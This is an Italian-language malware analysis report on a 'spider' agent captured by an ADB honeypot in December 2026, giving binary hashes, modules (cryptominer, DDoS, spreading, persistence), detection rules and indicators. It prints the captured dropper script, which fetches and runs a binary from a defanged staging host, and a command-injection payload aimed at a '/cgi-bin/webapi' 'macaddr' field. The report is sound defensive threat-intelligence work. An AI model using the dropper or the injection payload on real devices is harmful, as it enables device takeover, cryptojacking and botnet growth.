# 21 — Agente `spider` (cattura del 2026-12-09)

Analisi statica del binario `x86_64` (dimensione e stringhe confrontate sulle altre 13 build). Nessun indirizzo è stato contattato.

## 1. Cattura

`104.43.15[.]41` si collega alla porta ADB dell'honeypot il `2026-12-09` alle `09:19:13 UTC` (sessione di 38 secondi, utente `root`) ed esegue, riga per riga in una shell interattiva:

```sh
U=hxxp://45.198.224[.]34:48180/spider
A=$(uname -m 2>/dev/null)
case $A in x86_64|amd64)AS=x86_64;; i?86)AS=x86;; armv5*)AS=armv5l;; armv4*)AS=armv4l;;
  armv6*)AS=armv6l;; armv7*)AS=armv7l;; armv8*|aarch64|arm64)AS=aarch64;;
  ppc440*)AS=powerpc-440fp;; ppc*)AS=powerpc;; mips*)AS='mips mipsel';;
  sh4*)AS=sh4;; m68k)AS=m68k;; sparc*)AS=sparc;; arc*)AS=arc;; *)AS=;; esac
[ -n "$AS" ] || exit 1
D=; for X in /usr/bin /usr/sbin /bin /sbin /var/run /dev /var/tmp /tmp; do [ -w $X ] && D=$X && break; done
[ -n "$D" ] || exit 1; B=$D/.s$$; rm -f $B
export SPIDER_NAME=selfrep
for A in $AS; do curl -fsSL -m 90 $U.$A >$B || wget -qO- -T 90 $U.$A >$B || uclient-fetch -qO- $U.$A >$B || continue
  chmod 755 $B; $B >/dev/null 2>&1 && { echo F$((55*55)); rm -f $B; exit 0; }; done
```

(riformattato; l'originale è su righe separate e ripete il ciclo con `busybox wget` e `toybox wget`.) Il file scaricato è `/spider.<arch>`; per `mips*` prova prima `mips` poi `mipsel`. Il programma viene eseguito in primo piano e, se termina con successo, lo script stampa `F3025` (`55*55`) e lo cancella: se il programma resta attivo, deve quindi staccarsi dal terminale (deduzione dallo script, non verificata). Lo script elenca anche `sparc`: nessun file `sparc` è stato catturato.

Il nome nascosto del file temporaneo è `.s<PID>` nella prima directory scrivibile tra `/usr/bin`, `/usr/sbin`, `/bin`, `/sbin`, `/var/run`, `/dev`, `/var/tmp`, `/tmp`. La variabile d'ambiente `SPIDER_NAME=selfrep` è passata al programma.

Lo script è in [adb_spider_installer.sh](adb_spider_installer.sh); sorgente C e stringhe in [decompiled/](decompiled/spider_x86_64_dffaa3b6.c) e [stringhe/](stringhe/spider_x86_64_stringhe.txt).

## 2. I binari

Tutti: ELF statici, senza simboli; stessa funzionalità (stringhe `Spider-UA`, `kawpow selftest`, `PRI * HTTP/2.0`, `minecraft:brand` in tutti e 14).

| Architettura | Dimensione | SHA-256 |
|---|---|---|
| x86_64 | 771976 | `dffaa3b6fc301eee556a645fedc16e37be496abaaae197ebfd0558956c9b12a6` |
| x86 | 737720 | `e43ec557b678021c6d3b1be53a36b4f1b3ac58fef34f0d2eb57dc66e768e96bf` |
| aarch64 | 818560 | `eff2027356c914bbcbbd052e8c323ec74dd24d776fa147fa7d01ffb62124e691` |
| armv7l | 808196 | `b682f73d6e52ba7a8e00b31b936dbcf2743ac47316e580ceeaae82a1d5be8568` |
| armv6l | 832360 | `d0b993e243a17a4d690b80030d37e100f9ccce7cc99addc9d9adb77c34c49118` |
| armv5l | 812016 | `73b6f74f75d46139b495817805b5440f8b5340a6879644ca70e9f2ccceea9319` |
| armv4l | 815732 | `f67ee84f892e04997148415a2195ba374e539e57ff2173fe4bfb355a62245e21` |
| mips | 1147980 | `aa19f69b169c46ec7288cfa60a02164919986fb193f4d624f42421fc5f13bef0` |
| mipsel | 1151500 | `f5bb5c17ce9d228c3b30619fcdb14aa42a3c31b91b5010e4b66df1e9cd1a483f` |
| powerpc | 815972 | `2c5caaa2429215ebe372d9732220cbd0a3037fc167adf89c8b541903a9b99865` |
| powerpc-440fp | 815972 | `99f2eda79812a4f20f4acaceb24f4b52353fa88aeea464c9d14d7d1c71d7b422` |
| sh4 | 731424 | `0286c20415c10f4d454421938a52566a5b2489517c11b4b00706726a3fd1c026` |
| m68k | 766060 | `20c703ad7985643f7d2614375f422a033aa5d0998fe4f1a3689ebd2c3d3087ef` |
| arc | 658180 | `60b2109a67ea40d9b64d524d2f19491ada41dddabc3e2c2ca697f07996626a8b` |

## 3. Moduli (dalle stringhe del binario `x86_64`)

| Modulo | Evidenze |
|---|---|
| **Miner** | `spiderminer/2.0-xmr`, `spiderminer-bench`; autotest `randomx selftest` e `kawpow selftest`; opzioni `-c <config.json> [-b auto\|cpu\|cuda\|gl] [-t <thread>] [--bench <s>] [--selftest]`; rilevamento GPU (`/proc/driver/nvidia/gpus`, `/sys/class/drm`); `hugepages` |
| **DDoS** | User-Agent a rotazione (sei stringhe Chrome/Edge/Android) e `Spider-UA`; richieste HTTP/1.1 con `Cookie`/`Accept-Language`; preambolo HTTP/2 `PRI * HTTP/2.0`; TLS (`spider-tls`); UDP con `Via: SIP/2.0/UDP`; pacchetti di giochi (`TSource Engine Query`, `getinfo xxx`, `connect "`, `MC\|Brand`/`minecraft:brand`); parametri `syn,ack,psh`, `spray`, `spoof`, `range`, `proto`, `payload`; per lo spoofing legge `/proc/net/arp` e `/proc/net/route` |
| **Diffusione** | richiesta `POST /cgi-bin/webapi` con corpo JSON `{"operation":"set_wifi_client","macaddr":"%s"}` e iniezione nel campo `macaddr` (`1" &&0; BEGIN{system("%s")} #`); esecuzione di uno script con `echo '…'>>/tmp/.fsb; sh /tmp/.fsb`. Il dispositivo preso di mira non è stato identificato |
| **Persistenza** | scrive in `/etc/profile.d/<nome>`, `~/.config/systemd/user`, `/etc/systemd/system/`, crontab (`/var/spool/cron/`); percorsi di lavoro `/data/local/tmp`, `/dev/shm`, `/var/tmp` |
| **Ispezione di processi** | `/proc/<pid>/{exe,cmdline,comm,cwd,fd,stat,status,smaps_rollup}` e `/proc/self/oom_score_adj` |
| **Stato** | stringa di formato `C%d,%d,%ld,%s,%s;` |
| **Informazioni sul sistema** | `/proc/cpuinfo`, `/proc/meminfo`, `/proc/stat`, `/proc/net/dev`, `/proc/net/tcp`, `boot_id`, hostname, indirizzi MAC |

## 4. Rilevamento

| Dove | Cosa cercare |
|---|---|
| Rete (ingresso) | sessioni ADB che eseguono `case $A in x86_64\|amd64)AS=…` e scaricano `/spider.<arch>` da una porta alta |
| Rete (uscita) | richieste a `hxxp://45.198.224[.]34:48180/spider.<arch>` |
| Host | file nascosti `.s<PID>` in `/usr/bin`, `/dev`, `/var/tmp`, `/tmp`; variabile d'ambiente `SPIDER_NAME` |
| File | regola `Spider_Miner_DDoS_Agent` in [`yara/poseidon_spider_rupy_ldcfg.yar`](../../../../yara/poseidon_spider_rupy_ldcfg.yar) |

## 5. Indicatori

| Tipo | Valore | Ruolo |
|---|---|---|
| IPv4 | `104.43.15[.]41` | sorgente ADB |
| IPv4 | `45.198.224[.]34:48180` | staging (`/spider.<arch>`) |
| Stringa | `spiderminer/2.0-xmr`, `Spider-UA`, `SPIDER_NAME=selfrep` | binario e script |

## 6. Limiti

- **Nessun indirizzo di server o pool è in chiaro nel binario.** Il miner richiede un file di configurazione (`-c config.json`) e il resto della configurazione non è stato trovato: server di controllo, pool e portafoglio restano sconosciuti.
- Solo la versione `x86_64` è stata esaminata in dettaglio; le altre sono confrontate per dimensione e stringhe.
- Il bersaglio del modulo `/cgi-bin/webapi` non è identificato.
- La funzione di `SPIDER_NAME=selfrep` è dedotta dal nome; non è stata verificata la lettura della variabile.
